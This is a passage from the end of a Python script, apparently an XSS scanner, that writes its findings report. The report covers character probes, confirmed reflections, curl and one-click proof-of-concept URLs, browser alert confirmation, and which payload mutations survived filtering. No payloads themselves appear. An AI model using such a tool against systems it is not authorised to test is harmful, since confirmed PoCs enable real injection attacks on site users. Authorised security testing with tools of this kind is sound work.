        lines.append(f"  verdict: {row['verdict']}")
        if row.get("note"):
            lines.append(f"  note: {_safe_text(row['note'])}")
        if row.get("chars"):
            lines.append("  char probe: " + ", ".join(f"{c}={v}" for c, v in row["chars"].items()))
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (evidence: {row['evidence_name']}): "
                          f"{_safe_text(row['evidence_payload'])}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("poc_url"):
                lines.append(f"  one-click PoC URL: {row['poc_url']}")
            if row.get("rendered_at"):
                lines.append(f"  rendered at: {row['rendered_at']}")
            if row.get("browser_confirmed"):
                lines.append(f"  browser-confirmed: alert fired, message={row.get('browser_message')!r}")
            if row.get("screenshot"):
                lines.append(f"  screenshot: {row['screenshot']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for m in row.get("mutations", []):
            if "error" in m:
                continue
            tag = "INTACT" if m.get("reflected_intact") else "blocked/modified"
            lines.append(f"    [{tag}] {m['name']}: {_safe_text(m['payload'])}")
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
